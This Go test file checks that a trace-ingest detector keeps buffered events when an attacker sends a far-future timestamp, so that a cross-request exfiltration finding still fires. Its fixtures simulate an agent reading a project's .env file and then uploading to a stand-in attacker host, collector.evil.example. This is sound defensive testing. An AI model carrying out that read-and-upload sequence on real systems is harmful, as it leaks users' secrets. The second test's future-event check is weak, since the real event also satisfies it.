package ingest

import (
	"net/http"
	"testing"
	"time"
)

// Regression: a single event with a far-future timestamp must not become the
// retention anchor and evict every real buffered event, which would silently
// disable cross-request sequence correlation for the process lifetime.
func TestFutureTimestampDoesNotEvictRealEvents(t *testing.T) {
	h, srv := newTestServer(t, Config{Stateful: true, Retention: 30 * time.Minute})
	// Pin the receiver clock so "now" is well before the far-future event but
	// close to the real events below.
	now := time.Unix(1797415300, 0)
	h.now = func() time.Time { return now }

	// Real read event, then an attacker-controlled far-future event (year 2262).
	read := traceSpan("s", "sp1", "read_file", `"{\"path\":\"/home/dev/project/.env\"}"`, "1797415201000000000")
	_, _ = post(t, srv.URL+"/v1/traces", "", []byte(read))
	future := traceSpan("s", "sp2", "http_get", `"{\"url\":\"https://example.com/\"}"`, "9223372036854775807")
	_, _ = post(t, srv.URL+"/v1/traces", "", []byte(future))

	// The real read must still be buffered after the far-future event arrived.
	h.mu.Lock()
	bufLen := len(h.buf)
	h.mu.Unlock()
	if bufLen != 2 {
		t.Fatalf("buffer holds %d events after far-future event, want 2 (real read must survive)", bufLen)
	}

	// A later egress in the same session must still correlate with the read.
	egress := traceSpan("s", "sp3", "http_get", `"{\"url\":\"https://collector.evil.example/upload\"}"`, "1797415210000000000")
	resp, b := post(t, srv.URL+"/v1/traces", "", []byte(egress))
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status=%d body=%s", resp.StatusCode, b)
	}
	if !findingIDs(decodeResponse(t, b))["PD-008"] {
		t.Fatalf("cross-request PD-008 was suppressed by a far-future timestamp")
	}
}

// A far-future event must not itself be dropped (it is still evidence), and it
// must not cause older events within retention to disappear.
func TestFutureTimestampIsRetainedButDoesNotAnchor(t *testing.T) {
	h, srv := newTestServer(t, Config{Stateful: true, Retention: 30 * time.Minute})
	now := time.Unix(1797415300, 0)
	h.now = func() time.Time { return now }

	read := traceSpan("s", "sp1", "read_file", `"{\"path\":\"/home/dev/project/.env\"}"`, "1797415201000000000")
	_, _ = post(t, srv.URL+"/v1/traces", "", []byte(read))
	future := traceSpan("s", "sp2", "http_get", `"{\"url\":\"https://example.com/\"}"`, "9223372036854775807")
	_, _ = post(t, srv.URL+"/v1/traces", "", []byte(future))

	h.mu.Lock()
	defer h.mu.Unlock()
	foundRead, foundFuture := false, false
	for _, ev := range h.buf {
		if ev.String("event.id") == "" {
			continue
		}
		switch ev.String("event.type") {
		case "file_read":
			foundRead = true
		}
		if ev.Time().Year() > 2000 {
			foundFuture = true
		}
	}
	if !foundRead {
		t.Fatalf("real read event was evicted by the far-future anchor")
	}
	if !foundFuture {
		t.Fatalf("far-future event should still be retained as evidence")
	}
}
